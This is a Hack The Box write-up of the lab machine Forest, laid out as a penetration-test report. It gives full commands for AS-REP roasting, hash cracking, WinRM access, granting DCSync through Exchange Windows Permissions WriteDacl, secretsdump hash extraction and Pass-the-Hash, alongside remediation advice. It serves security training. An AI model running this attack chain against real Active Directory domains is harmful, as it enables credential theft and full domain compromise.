---
title: "forest — Hack The Box Writeup"
description: "Active Directory kill chain on Forest: anonymous LDAP, AS-REP roasting, and an Account Operators to Exchange Windows Permissions WriteDacl path to DCSync."
category: "HTB Writeup"
tags: [hackthebox, active-directory, windows, asreproast, dcsync, kerberos]
date: 2026-11-20
published: true
status: archive
---

## Summary

| Field | Value |
|---|---|
| Machine | Forest |
| Platform | Hack The Box |
| Target IP | 10.129.103.72 |
| OS | Windows Server 2016 Standard (Build 14393) |
| Domain | htb.local |
| Computer | FOREST (Domain Controller) |
| Difficulty | Easy |
| Classification | Official |
| Machine Author(s) | egre55 & mrb3n |
| Prepared By | k1ph4ru |
| User Flag | `[REDACTED]` |
| Root Flag | `[REDACTED]` |

AREA|LESSONS LEARNED
---|---
**Objective** | Exploit an Exchange-enabled Active Directory forest and escalate from an unauthenticated position to Domain Admin.
**Key takeaway** | Anonymous LDAP binds plus Kerberos pre-authentication disabled on a service account yield an AS-REP roastable hash. `Account Operators` membership is enough to join the `Exchange Windows Permissions` group and grant DCSync.
**Most fun or interesting part of the training** | Chaining AS-REPRoast -> Account Operators -> Exchange Windows Permissions -> WriteDacl -> DCSync into a full domain compromise.
**Biggest struggle** | MD4 being unavailable in the local Python/OpenSSL build, which broke `dacledit.py`; resolved by using `bloodyAD` to grant DCSync.

**Items for further growth**
- Enumerate nested group memberships early with BloodHound instead of manual LDAP walks.
- Keep an alternate ACL-abuse toolchain (`bloodyAD`) ready when impacket ACL tooling fails on the host.

---

## Introduction

Forest is an easy Windows machine that hosts an Active Directory Domain Controller for the `htb.local` domain. Microsoft Exchange Server is installed in the environment and the domain controller permits anonymous LDAP binds, which can be used to enumerate domain objects. A service account (`svc-alfresco`) has Kerberos pre-authentication disabled, allowing an AS-REP roast. The recovered account is a nested member of the `Account Operators` group, which can be used to add a user to the Exchange `Exchange Windows Permissions` group. That group holds `WriteDacl` on the domain, which is leveraged to grant DCSync and dump the NTLM hashes, resulting in full domain compromise.

- Target: `10.129.103.72`
- Domain: `htb.local`
- Host: `FOREST.htb.local`

## Recommendations

I recommend patching the vulnerabilities identified during the testing to ensure that an attacker cannot exploit these systems in the future.  One thing to remember is that these systems require frequent patching and once patched, should remain on a regular patch program to protect additional vulnerabilities that are discovered at a later date.

## System: Forest

### Service Enumeration

A full TCP port scan was performed followed by service/version detection on the discovered ports.

```bash
ports=$(nmap -p- --min-rate=2000 -T4 10.129.103.72 | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)
nmap -p$ports -sC -sV 10.129.103.72
```

Key open ports:

| Port | Service | Notes |
|---|---|---|
| 53/tcp | domain | Simple DNS Plus |
| 88/tcp | kerberos-sec | Microsoft Windows Kerberos |
| 135/tcp | msrpc | Microsoft Windows RPC |
| 139/445/tcp | netbios-ssn / microsoft-ds | SMB |
| 389/636/tcp | ldap / ldapssl | Active Directory LDAP (Domain: htb.local) |
| 464/tcp | kpasswd5 | Kerberos password change |
| 593/tcp | http-rpc-epmap | RPC over HTTP |
| 3268/3269/tcp | globalcatLDAP(s) | Global Catalog |
| 5985/tcp | wsman | WinRM |
| 9389/tcp | adws | AD Web Services |

SMB OS discovery identified `FOREST` running `Windows Server 2016 Standard 14393` in workgroup `HTB`, domain `htb.local`, FQDN `FOREST.htb.local`. The host was added to `/etc/hosts`.

```bash
echo "10.129.103.72 forest.htb.local htb.local" | sudo tee -a /etc/hosts
```

**Vulnerability Analysis**

*Initial Shell Vulnerability Exploited*

**Severity: High**

**Vulnerability Explanation**

The domain controller allows anonymous LDAP binds and a service account has Kerberos pre-authentication disabled. Anonymous enumeration reveals the service account, whose AS-REP hash can be requested and cracked offline.

```bash
ldapsearch -x -H ldap://10.129.103.72:389 -b "dc=htb,dc=local"
```

The `svc-alfresco` account was found in `OU=Service Accounts`.

**Vulnerability Fix**

Disable anonymous LDAP binds and re-enable Kerberos pre-authentication on all accounts (do not set the `DONT_REQ_PREAUTH` userAccountControl flag), and enforce strong service-account passwords.

### Exploitation & Low Privilege Shell

Steps to reproduce:

1. Request the AS-REP hash for `svc-alfresco` (pre-auth disabled).
2. Crack the hash offline with John the Ripper.
3. Authenticate over WinRM and read the user flag.

**Proof of Concept Code**

```bash
# 1. AS-REPRoast
GetNPUsers.py htb.local/svc-alfresco -dc-ip 10.129.103.72 -no-pass -request

# $krb5asrep$23$REDACTED

# 2. Crack
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# <redacted>   ($krb5asrep$23$REDACTED

# 3. WinRM session
evil-winrm -i 10.129.103.72 -u svc-alfresco -p '<redacted>'
# or: nxc winrm 10.129.103.72 -u svc-alfresco -p '<redacted>'
```

Recovered credential:

```
svc-alfresco : <redacted>
```

### Local.txt

Command output:

```powershell
*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> type C:\Users\svc-alfresco\Desktop\user.txt
[REDACTED]
```

**Contents**

> [REDACTED]

### Privilege Escalation

**Vulnerability Analysis**

*Additional Priv Esc info*

`svc-alfresco` is a nested member of the `Account Operators` group and is also a member of `Remote Management Users`, `Privileged IT Accounts`, and `Service Accounts`. Account Operators members can create and modify users and add them to non-protected groups. BloodHound (`Shortest Path to High Value Targets`) shows that the `Exchange Windows Permissions` group has `WriteDacl` on the domain, which can be abused to grant DCSync.

**Vulnerability Exploited**

Excessive privileges through `Account Operators` membership, combined with `Exchange Windows Permissions` having `WriteDacl` over the domain object.

**Vulnerability Explanation**

A newly created user is added to `Exchange Windows Permissions`. Because that group has `WriteDacl` on the domain, the new user can grant itself DCSync rights and then replicate the domain's secrets (DRSUAPI), recovering the `Administrator` NTLM hash.

**Vulnerability Fix**

Remove unnecessary privileged group memberships (especially Exchange-related ACLs), audit and clean up weak ACLs such as `WriteDacl` granted to `Exchange Windows Permissions`, and restrict `Account Operators` delegation.

**Severity: Critical**

**Exploitation & Administrative Shell**

Steps to reproduce:

1. Create a new domain user as `svc-alfresco` and add it to `Exchange Windows Permissions`.
2. Grant the new user DCSync rights.
3. Dump the domain hashes and Pass-the-Hash as `Administrator`.

**Exploit Code**

```powershell
# As svc-alfresco over WinRM:
net user john abc123! /add /domain
net group "Exchange Windows Permissions" john /add /domain
net group "Remote Management Users" john /add /domain
```

```bash
# Grant DCSync to john (Exchange Windows Permissions has WriteDacl on the domain).
# impacket dacledit failed locally with "unsupported hash type MD4", so bloodyAD was used:
bloodyAD -H 10.129.103.72 -d htb.local -u john -p 'abc123!' add dcsync john
# [+] john is now able to DCSync

# Dump the domain credentials
secretsdump.py 'htb.local/john:abc123!@10.129.103.72' -just-dc-ntlm
```

Administrator hash recovered:

```
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
```

Pass-the-Hash to obtain an administrative shell:

```bash
# Equivalent to the write-up's psexec; wmiexec was used here.
wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:[REDACTED] administrator@10.129.103.72
```

### Proof.txt

Command output:

```powershell
C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
[REDACTED]
```

**Contents**

> [REDACTED]

## Conclusion

Forest demonstrates a full Active Directory kill chain that starts from an unauthenticated position. Anonymous LDAP enumeration exposed a service account with Kerberos pre-authentication disabled, and its AS-REP hash was cracked offline to recover the password `<redacted>`. The account's nested membership in `Account Operators` allowed the creation of a new user and its addition to `Exchange Windows Permissions`, a group holding `WriteDacl` on the domain object. That permission was abused to grant DCSync, and the resulting domain hash dump provided the `Administrator` NTLM hash used for Pass-the-Hash to read the root flag.

Key remediations are to disable anonymous LDAP binds, enforce Kerberos pre-authentication, remove excessive Exchange-related ACLs (`WriteDacl` on the domain), and review privileged group memberships such as `Account Operators`.
